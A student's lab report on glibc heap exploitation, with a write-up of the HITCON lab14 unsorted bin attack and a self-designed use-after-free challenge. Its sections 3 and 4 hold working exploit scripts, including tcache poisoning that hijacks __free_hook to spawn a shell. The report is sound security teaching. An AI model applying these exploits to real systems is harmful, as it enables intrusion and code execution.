<div class="cover">
<div class="cover-course">《软件与系统安全》</div>
<div class="cover-title">实验 2B 实验报告</div>
<div class="cover-sub">堆内存溢出的利用（Linux glibc ptmalloc2）</div>
<table class="cover-info">
<tr><td>姓　　名</td><td>潘政跃</td></tr>
<tr><td>学　　号</td><td>292628015059014</td></tr>
<tr><td>实验名称</td><td>实验 2B：堆内存溢出与堆利用</td></tr>
<tr><td>完成日期</td><td>2026 年 12 月 8 日</td></tr>
<tr><td>代码仓库</td><td>https://github.com/joigy/lab2a.git</td></tr>
</table>
</div>

<div class="toc" markdown="1">

## 目录

- 1　实验概述
- 2　堆与 ptmalloc2 基础
- 3　复现题：HITCON Training lab14 magic heap
- 4　自命题：NoteHeap
- 5　总结
- 附录 A　实验环境与复现方法
- 附录 B　源码与利用脚本索引
- 附录 C　Git 提交与仓库说明

</div>

# 1 实验概述

## 1.1 实验目标

本实验以 Linux glibc 的 ptmalloc2 分配器为对象，目标是：

- 理解堆内存的组织方式：chunk 的头部、用户数据、对齐与标志位；
- 理解 bins 的分类与管理：fastbin、small bin、unsorted bin、large bin；
- 理解 malloc/free 的关键流程：切分、合并、unsorted bin 的插入与取出；
- 掌握两类常见堆漏洞：Use-After-Free（UAF）与 Double Free；
- 复现一个经典的 Unsorted Bin Attack 赛题，并独立设计一道堆利用 CTF 题。

## 1.2 作业要求与完成情况

| 要求 | 完成情况 |
|---|---|
| 从 CTF-wiki 的 Large Bin Attack / Unsorted Bin Attack 中任选一题复现并写 writeup | 选择 Unsorted Bin Attack，复现 HITCON Training lab14 magic heap，并补充原理验证程序 |
| 自出一道与堆利用相关的 CTF 赛题，给出详细解析 | 设计并实现 32 位 NoteHeap，漏洞为 UAF，预期解法为 unsorted bin 泄露 + tcache poisoning + \_\_free\_hook 劫持 |

## 1.3 实验环境

- 复现题 magic heap：Ubuntu 16.04 / glibc 2.23 / x86-64。Unsorted Bin Attack 在 glibc 2.29 之后增加了完整性检查，因此必须使用 2.23 环境复现。
- 自命题 NoteHeap：Ubuntu 20.04 / glibc 2.31 / i386。该版本带 tcache，但没有 2.32 引入的 safe-linking，适合练习 tcache poisoning。

<img class="fig" src="images/fig_env_2b.png">
<p class="caption">图 1-1　两套运行环境：glibc 2.23（复现题）与 glibc 2.31（自命题）</p>

# 2 堆与 ptmalloc2 基础

## 2.1 堆的来源

用户调用 `malloc` 时，glibc 并不总是直接向内核申请内存。主分配区通过 `brk` 扩展堆顶（`start_brk` 到 `brk`），大块内存则通过 `mmap` 建立匿名映射。ptmalloc2 在用户态维护空闲 chunk 链表，尽量避免频繁系统调用。

```text
0x00000000
    ...
    代码段 / 数据段 / BSS
    start_brk  --------- 堆底
    [ 已分配的 chunk ]
    [ 空闲的 chunk   ]
    brk        --------- 堆顶（动态增长）
    ...
    mmap 映射区（libc.so 等）
    栈
0xFFFFFFFF
```

## 2.2 chunk 的结构

一个 chunk 由头部和用户数据组成，头部至少包含 `prev_size` 与 `size` 两个字段。`size` 的低三位被复用为标志位：

- `P`（PREV_INUSE）：前一个 chunk 是否正在使用；
- `M`（IS_MMAPPED）：是否由 mmap 分配；
- `A`（NON_MAIN_ARENA）：是否属于非主分配区。

```c
struct malloc_chunk {
    INTERNAL_SIZE_T      mchunk_prev_size;  // 前一个 chunk 空闲时有效
    INTERNAL_SIZE_T      mchunk_size;       // 大小 + P/M/A
    struct malloc_chunk *fd;                // 空闲时：前向指针
    struct malloc_chunk *bk;                // 空闲时：后向指针
    struct malloc_chunk *fd_nextsize;       // large bin 使用
    struct malloc_chunk *bk_nextsize;
};
```

已分配 chunk 的用户数据从 `chunk + 0x10` 开始（64 位）。由于下一个 chunk 的 `prev_size` 可以复用，`malloc_usable_size` 通常比请求大小略大。

## 2.3 bins 的分类

| 类别 | 数量 | 组织方式 | 特点 |
|---|---|---|---|
| fastbin | 10 | 单链表（LIFO） | 小块，不合并，P 位恒为 1 |
| small bin | 62 | 双向链表（FIFO） | 固定大小，精确匹配 |
| unsorted bin | 1 | 双向链表（FIFO） | free 后的"中转站"，malloc 时再分类 |
| large bin | 63 | 双向链表 | 按大小分组，支持 best fit |

在 64 位下，fastbin 的最大 chunk 为 0x80（默认 `global_max_fast = 0x80`），tcache 出现后很多小块会先进入 tcache。

## 2.4 malloc 与 free 的关键流程

`free(p)` 的主要逻辑：

1. 检查 chunk 是否合法；
2. 若大小在 fastbin 范围内，直接插入 fastbin 头部；
3. 否则尝试与后一个 chunk 合并（若其空闲），再与前一个 chunk 合并（通过 `prev_size` 与 P 位定位）；
4. 合并后插入 unsorted bin 头部（`unsorted->fd = p`）。

`malloc(size)` 的主要逻辑：

1. 计算 `nb = request2size(size)`；
2. 先在 fastbin、small bin 中查找；
3. 若没有，则遍历 unsorted bin：把每个 chunk 取出，按大小放入对应的 small/large bin；若大小正好等于 `nb`，直接返回；
4. 若仍没有，则从 top chunk 切分，或通过 `brk/mmap` 扩展。

Unsorted Bin Attack 的关键就在第 3 步：

```c
victim = unsorted_chunks(av)->bk;
bck = victim->bk;

/* remove from unsorted list */
unsorted_chunks(av)->bk = bck;
bck->fd = unsorted_chunks(av);
```

如果攻击者能控制 `victim->bk`，就能让 `bck->fd` 指向任意地址，从而把一个很大的值（unsorted bin 头地址）写到目标位置。

## 2.5 glibc 2.23 与 2.31 的差异

| 特性 | glibc 2.23 | glibc 2.31 |
|---|---|---|
| tcache | 无 | 有（每线程 64 个 bin，LIFO） |
| tcache 上限 | — | 0x410（64 位）/ 0x408（32 位） |
| tcache 安全检查 | — | `key` 字段 + 链表扫描，检测 double free |
| safe-linking | 无 | 无（2.32 才引入） |
| unsorted bin attack | 可用 | 2.29 起增加 `bck->fd == victim` 检查，通常不可用 |
| \_\_free\_hook / \_\_malloc\_hook | 存在 | 存在（2.34 移除） |

这些差异直接决定了：复现题必须用 2.23；自命题在 2.31 下应改用 tcache poisoning + \_\_free\_hook。

## 2.6 常见堆漏洞

- **堆溢出**：写入长度超过 chunk 的用户区，覆盖相邻 chunk 的头部或数据；
- **Use-After-Free**：free 后指针未置空，仍可读写已释放的内存；
- **Double Free**：同一指针被释放两次，导致同一 chunk 在 bin 中出现两次，进而实现任意地址分配；
- **Off-by-One**：越界写一个字节，常用来修改相邻 chunk 的 size 或 P 位。

# 3 复现题：HITCON Training lab14 magic heap

## 3.1 题目来源与条件

题目来自 CTF-wiki 的 Unsorted Bin Attack 页面（`pwn/linux/user-mode/heap/ptmalloc2/unsorted-bin-attack/`），原始仓库为 HITCON Training lab14。

checksec：64 位、非 PIE、NX、Canary、Partial RELRO。程序自己实现了一个极简的堆管理器：

```c
char *heaparray[10];
unsigned long int magic = 0;

void create_heap();   // 申请 size 大小的 chunk，读入内容
void edit_heap();     // 按 idx 编辑，长度由用户输入
void delete_heap();   // 释放并置 NULL
void l33t() { system("cat ./flag"); }

int main() {
    ...
    case 4869:
        if (magic > 4869) { puts("Congrt !"); l33t(); }
        else puts("So sad !");
}
```

目标很明确：让全局变量 `magic > 4869`，然后输入菜单项 4869，即可执行 `cat ./flag`。

## 3.2 漏洞分析

`edit_heap` 中的长度完全由用户控制：

```c
if (heaparray[idx]) {
    printf("Size of Heap : ");
    read(0, buf, 8);
    size = atoi(buf);
    printf("Content of heap : ");
    read_input(heaparray[idx], size);   // 任意长度写入
}
```

`create_heap` 只按用户请求分配 chunk，而 `edit_heap` 不检查新长度是否超过原 chunk，因此可以溢出到相邻 chunk 的头部。

## 3.3 堆布局

按如下顺序申请：

```text
create(0x20)   -> chunk0，用户区 0x20，实际 chunk 0x30
create(0x80)   -> chunk1，实际 chunk 0x90
create(0x20)   -> chunk2，guard，防止 chunk1 与 top 合并
```

释放 chunk1 后，它进入 unsorted bin：

```text
低地址
+------------------+
| chunk0 (0x30)    |  <- 可溢出
+------------------+
| chunk1 (0x90)    |  <- free，fd/bk -> main_arena
|  prev_size       |
|  size = 0x91     |
|  fd = unsorted   |
|  bk = unsorted   |
+------------------+
| chunk2 (0x30)    |  <- guard
+------------------+
高地址
```

## 3.4 Unsorted Bin Attack 原理

当再次 `malloc(0x80)` 时，glibc 会从 unsorted bin 取出 chunk1：

```c
victim = unsorted_chunks(av)->bk;   // victim = chunk1
bck = victim->bk;                   // bck = magic - 0x10（被我们改写）
unsorted_chunks(av)->bk = bck;
bck->fd = unsorted_chunks(av);      // *(magic - 0x10 + 0x10) = magic
```

也就是说，`magic` 会被写成 unsorted bin 头地址（一个位于 libc 中的大数），必然大于 4869。

利用 payload 为：

```python
fake = (
    b"a" * 0x20            # 填满 chunk0 的用户区
    + p64(0)               # chunk1.prev_size
    + p64(0x91)            # chunk1.size（保持原大小与 P 位）
    + p64(0)               # fd，随意
    + p64(MAGIC - 0x10)    # bk，指向伪造 chunk，使 magic 落在 fd 字段
)
edit(0, len(fake), fake)
create(0x80, b"trigger")   # 触发 unsorted bin attack
```

> 为什么 `bk` 要写成 `magic - 0x10`？因为 glibc 把 `bck` 当作一个 chunk 指针，写入的是 `bck->fd`，即 `bck + 0x10`。因此要让写入落在 `magic`，就需要 `bck = magic - 0x10`。

## 3.5 原理验证程序

为了把攻击原语单独讲清楚，仓库中附带了 `2B/magicheap/unsorted_demo.c`，在 glibc 2.23 下把一个全局变量从 `0x11111111` 改成 unsorted bin 头地址：

<img class="fig" src="images/fig_unsorted_demo.png">
<p class="caption">图 3-1　Unsorted Bin Attack 原理验证：target 被改写为 unsorted bin 头地址</p>

这里有一个非常容易踩的坑：如果在 `free` 之后、触发 `malloc` 之前调用了 `printf`，而 stdout 还没有缓冲区，`printf` 内部会 `malloc` 一个缓冲区，从而提前触发 unsorted bin 的整理，把 victim 放进 small bin。此时再改写 `bk`，破坏的就是 small bin 链表，程序会报 `smallbin double linked list corrupted`。因此演示程序在开头调用了 `setvbuf(stdout, NULL, _IONBF, 0)`。

## 3.6 完整利用与结果

```python
create(0x20, b"dada")      # 0
create(0x80, b"dada")      # 1
create(0x20, b"dada")      # 2 guard

delete(1)
edit(0, 0x40, b"a"*0x20 + p64(0) + p64(0x91)
              + p64(0) + p64(0x6020c0 - 0x10))
create(0x80, b"trigger")

sendlineafter(b"Your choice :", b"4869")
```

<img class="fig" src="images/fig_magicheap.png">
<p class="caption">图 3-2　magicheap：攻击成功后输出 Congrt 与 flag</p>

## 3.7 小结与注意事项

- Unsorted Bin Attack 的效果是"把一个大数写到任意地址"，值不可控，但足以修改 `global_max_fast`、循环计数器、`magic` 等；
- 它依赖 `victim->bk` 可被控制；在 glibc 2.29 之后，`_int_malloc` 增加了 `bck->fd != victim` 的检查，该攻击基本失效；
- 堆题调试时要注意"隐式 malloc"：`printf`、`puts` 的缓冲区、`setvbuf` 等都可能改变堆状态；
- 本题的价值在于用最小的代码展示 unsorted bin 的核心机制，为后续 tcache/fastbin 利用打基础。

# 4 自命题：NoteHeap

## 4.1 设计目标

自命题需要"利用堆漏洞"并给出详细解析。为了让题目既有教学价值又不过于庞大，我设计了 32 位 Linux（glibc 2.31）下的 NoteHeap：

- 漏洞类型：Use-After-Free（释放后未置空）；
- 考察点：unsorted bin 泄露 libc、tcache 组织与 poisoning、`__free_hook` 劫持；
- 难度定位：中等，适合作为堆入门的第二题（第一题可以是普通的 UAF 改函数指针）；
- 预期解法唯一但步骤清晰，便于写 writeup。

## 4.2 程序功能

菜单提供 5 个功能，最多 16 条笔记：

```text
1. Add a note      # 申请 size 字节，读入 size 字节
2. Delete a note   # free 对应指针（漏洞：不置 NULL）
3. Show a note     # write(1, ptr, size)
4. Edit a note     # read(0, ptr, size)
5. Exit
```

核心数据结构：

```c
typedef struct {
    char *ptr;
    unsigned int size;
} Note;

static Note notes[MAX_NOTES];
```

## 4.3 漏洞分析

```c
static void delete_note(void) {
    int idx = read_int("Index: ");
    if (idx < 0 || idx >= MAX_NOTES || notes[idx].ptr == NULL) { ... }
    free(notes[idx].ptr);
    /* 漏洞：没有把 notes[idx].ptr 置为 NULL */
    puts("Deleted");
}

static void show_note(void) {
    ...
    write(STDOUT_FILENO, notes[idx].ptr, notes[idx].size);
}

static void edit_note(void) {
    ...
    read(STDIN_FILENO, notes[idx].ptr, notes[idx].size);
}
```

`delete_note` 释放后指针仍然保留，`show_note` 与 `edit_note` 只检查指针非空，因此可以对已释放的 chunk 进行读写。这是典型的 UAF，且同时具备"读"和"写"能力，危害很大：

- 读：泄露 free chunk 中的 fd/bk，从而泄露 libc 或 heap 地址；
- 写：修改 free chunk 的 fd，实现 tcache poisoning 或 fastbin dup。

保护机制：32 位、非 PIE、NX、Partial RELRO、无 Canary。checksec 见 2A 报告图 1-2 中的 `noteheap` 一行。

## 4.4 利用思路

### 4.4.1 第一步：unsorted bin 泄露 libc

tcache 在 2.31 中的默认上限是 0x410（64 位）/ 0x408（32 位）。申请一个 **0x500** 的 chunk（超过 tcache 上限），释放后它会进入 unsorted bin。此时它的前 8 个字节是 `fd` 和 `bk`，都指向 main_arena 中的 unsorted bin 头。

```python
add(0, 0x500, b"A" * 0x500)
add(1, 0x20, b"B" * 0x20)     # 防止与 top 合并
delete(0)
leak = u32(show(0, 0x500)[:4])
```

泄露值与 libc 基址的偏移需要在目标 libc 上标定。仓库中的 `scripts/calib_arena.c` 会在运行时读取 `/proc/self/maps` 得到 libc 基址，再与泄露值相减：

```c
void *a = malloc(0x500);
void *b = malloc(0x20);
free(a);
leak = *(unsigned int *)a;      /* unsorted bin fd */
```

在 glibc 2.31 i386 上实测偏移为 **0x1eb778**：

```text
leak = 0x40a20778
libc_base = 0x40835000
offset = 0x1eb778
```

于是：

```python
libc_base = leak - 0x1eb778
system    = libc_base + libc.symbols["system"]
free_hook = libc_base + libc.symbols["__free_hook"]
```

### 4.4.2 第二步：tcache poisoning

tcache 是 LIFO 的单链表。释放两个 0x20 的 chunk 后，链表头是"最后释放的那个"：

```text
delete(2)  -> tcache: 2
delete(3)  -> tcache: 3 -> 2
```

此时用 UAF 的 `edit(3)` 修改 **头节点 3** 的 `fd`：

```python
edit(3, p32(free_hook).ljust(0x20, b"\x00"))
```

链表变成：

```text
tcache: 3 -> __free_hook
```

接下来两次 `add(0x20)`：

1. 第一次返回 chunk3，tcache 头变成 `__free_hook`，计数减 1；
2. 第二次返回 `__free_hook`，程序把这次 `read` 的内容写到 `__free_hook`。

```python
add(4, 0x20, b"E" * 0x20)                  # 取回 chunk3
add(5, 0x20, p32(system).ljust(0x20, b"\x00"))  # __free_hook = system
```

> 为什么必须修改**头节点**而不是尾节点？`tcache_get` 只有在 `counts[tc_idx] > 0` 时才会从链表头取。若修改的是尾节点，取到它时计数已经为 0，下一次 malloc 就不会再走 tcache，伪造的指针永远不会被返回。这是 tcache poisoning 的高频错误。

### 4.4.3 第三步：触发 \_\_free\_hook

`__free_hook` 是 glibc 提供的一个函数指针，若不为空，`free()` 会优先调用它，参数就是待释放的指针。把 `__free_hook` 写成 `system` 后，只需要释放一块内容为 `"/bin/sh"` 的 chunk：

```python
add(6, 0x20, b"/bin/sh\x00".ljust(0x20, b"\x00"))
delete(6)          # free(ptr) -> system(ptr) -> system("/bin/sh")
```

此时 `system` 的参数正是 chunk 的用户数据地址，内容为 `"/bin/sh\0"`，因此直接获得 shell。

## 4.5 完整 exp

```python
# 1. unsorted bin leak
add(0, 0x500, b"A" * 0x500)
add(1, 0x20, b"B" * 0x20)
delete(0)
leak = u32(show(0, 0x500)[:4])
libc_base = leak - 0x1EB778

system    = libc_base + libc.symbols["system"]
free_hook = libc_base + libc.symbols["__free_hook"]

# 2. tcache poisoning
add(2, 0x20, b"C" * 0x20)
add(3, 0x20, b"D" * 0x20)
delete(2)
delete(3)
edit(3, p32(free_hook).ljust(0x20, b"\x00"))

add(4, 0x20, b"E" * 0x20)
add(5, 0x20, p32(system).ljust(0x20, b"\x00"))

# 3. trigger
add(6, 0x20, b"/bin/sh\x00".ljust(0x20, b"\x00"))
delete(6)
```

## 4.6 运行结果

<img class="fig" src="images/fig_noteheap.png">
<p class="caption">图 4-1　NoteHeap：UAF + tcache poisoning 劫持 __free_hook 并获得 shell</p>

## 4.7 题目解析与设计说明

### 4.7.1 为什么这样设计

- **必须有读能力**：只有写没有读，就无法泄露 libc，题目会退化成"盲打"，难度过高且不适合教学；
- **0x500 的泄露 chunk**：刻意超过 tcache 上限，使 free 直接进入 unsorted bin。若用 0x100，会先进入 tcache，fd 是 heap 指针而不是 libc 指针；
- **0x20 的小 chunk**：走 tcache，便于演示 poisoning；
- **`__free_hook` 而不是 `__malloc_hook`**：在 2.31 中 `__free_hook` 仍然有效，且触发条件简单（一次 free），不需要构造 one_gadget 约束。

### 4.7.2 非预期解法与防御

- **Double Free**：在 2.31 中，tcache 会检查 `key` 并扫描链表，连续或非连续的重复释放都可能触发 `free(): double free detected in tcache 2`。本题的预期解法不需要 double free，只用一次 free + UAF 写，因此不会被检测。
- **fastbin dup**：若先把 tcache 填满（7 个），再释放小块进入 fastbin，也可以做 fastbin dup；但本题预期路径更短。
- **防御思路**：把 `delete` 后的指针置 NULL；在 `show/edit` 中增加"是否已释放"的状态位；使用 `malloc_usable_size` 校验；或启用 tcache 的 safe-linking（2.32+）。

### 4.7.3 难度与考察点

| 维度 | 说明 |
|---|---|
| 漏洞发现 | 需要注意到 delete 未置空，且 show/edit 只判空 |
| 信息泄露 | 需要知道 tcache 上限，选择 > 0x410 的 chunk 进入 unsorted bin |
| 堆布局 | 需要 guard chunk 防止与 top 合并 |
| tcache 机制 | 需要理解 LIFO、counts、为什么改头节点 |
| 劫持目标 | 需要知道 `__free_hook` 的调用时机与参数 |

## 4.8 小结

NoteHeap 把 UAF 的"读"和"写"两个能力都用上了：读用来泄露 libc，写用来污染 tcache。它的利用链清晰、步骤固定，适合作为堆利用的入门到进阶过渡题。相比 magicheap 的"一次攻击改一个变量"，NoteHeap 更接近真实 CTF 中"泄露—伪造—劫持"的完整流程。

# 5 总结

## 5.1 堆利用的一般方法论

1. **先判断 libc 版本**：2.23 没有 tcache，2.31 有 tcache，2.32+ 有 safe-linking，利用方式完全不同；
2. **找漏洞原语**：溢出、UAF、double free、off-by-one；
3. **确定目标**：泄露 libc / heap、任意地址写、控制流劫持；
4. **设计堆布局**：用 guard chunk 隔离、用大小绕过 tcache、用 free 顺序控制链表头；
5. **选择劫持点**：GOT、`__free_hook`、`__malloc_hook`、`exit_funcs`、IO_FILE vtable 等；
6. **验证与复现**：每一步都打印地址/内容，确认与预期一致。

## 5.2 2.23 与 2.31 的利用差异

| 场景 | 2.23 | 2.31 |
|---|---|---|
| 小块释放 | 直接进 fastbin | 先进 tcache（未满时） |
| 泄露 libc | unsorted bin 的 fd/bk | unsorted bin（需绕过 tcache） |
| 任意分配 | fastbin dup / unsorted bin attack | tcache poisoning / fastbin dup |
| double free | 容易 | tcache 有检测，需要绕过 |
| 钩子 | `__malloc_hook` / `__free_hook` | 同样可用 |

## 5.3 排错清单

- free 后程序行为异常：检查是否有隐式 malloc（printf、setvbuf、异常处理）；
- tcache poisoning 不生效：检查是否改错节点、counts 是否为 0；
- 泄露值不对：确认 chunk 是否真的进了 unsorted bin（大小是否超过 tcache 上限、是否与 top 合并）；
- 地址算错：区分 libc 基址、main_arena 偏移、符号偏移；
- 程序在 free 时崩溃：检查 `__free_hook` 是否被写成了非法地址，或 chunk 头部是否被破坏。

## 5.4 Best Practice

- 用 `setvbuf` 关闭缓冲，避免隐式 malloc 干扰堆布局；
- 每次 malloc/free 后打印 chunk 地址与大小，画出示意图；
- 泄露成功后先计算并校验 libc 基址的页对齐；
- 劫持 `__free_hook` 时，把命令字符串放在 chunk 数据中，避免依赖 libc 中的 `"/bin/sh"`；
- 保留完整的调试日志，报告中每个地址都能对应到一次真实运行。

# 附录 A　实验环境与复现方法

## A.1 容器

```bash
# glibc 2.23（复现题）
docker run -d --name exp16 --platform linux/amd64 \
  -v "$PWD/lab2a:/work" ubuntu:16.04 sleep infinity

# glibc 2.31（自命题）
docker run -d --name exp2 --platform linux/386 \
  -v "$PWD/lab2a:/work" i386/ubuntu:20.04 sleep infinity
```

## A.2 运行

```bash
# 复现题
cd 2B/exploit && AUTO=1 python3 magicheap.py

# 自命题
cd 2B/exploit && AUTO=1 python3 noteheap.py
```

## A.3 重新编译

```bash
# 复现题（容器内，Ubuntu 16.04）
docker exec exp16 bash -lc 'cd /work/2B/magicheap && gcc magicheap.c -o magicheap'

# 自命题（容器内，Ubuntu 20.04 i386）
docker exec exp2 bash -lc 'cd /work/2B/noteheap && make'
```

# 附录 B　源码与利用脚本索引

| 文件 | 说明 |
|---|---|
| `2B/magicheap/magicheap.c` | 复现题源码 |
| `2B/magicheap/magicheap` | 复现题二进制 |
| `2B/magicheap/unsorted_demo.c` | Unsorted Bin Attack 原理验证 |
| `2B/noteheap/noteheap.c` | 自命题源码 |
| `2B/noteheap/noteheap` | 自命题二进制 |
| `2B/noteheap/flag` | 演示用 flag |
| `2B/exploit/magicheap.py` | 复现题 exp |
| `2B/exploit/noteheap.py` | 自命题 exp |
| `scripts/calib_arena.c` | 泄露偏移标定程序 |

# 附录 C　Git 提交与仓库说明

完整源码、利用脚本、日志与报告均提交在：

```text
https://github.com/joigy/lab2a.git
```

仓库按 `2A/`、`2B/` 分目录组织，包含靶机源码、编译脚本、利用脚本、运行日志与截图。实验提交包中的 `潘政跃_292628015059014_ex2B_src` 目录即为该仓库的 `2B/` 部分。

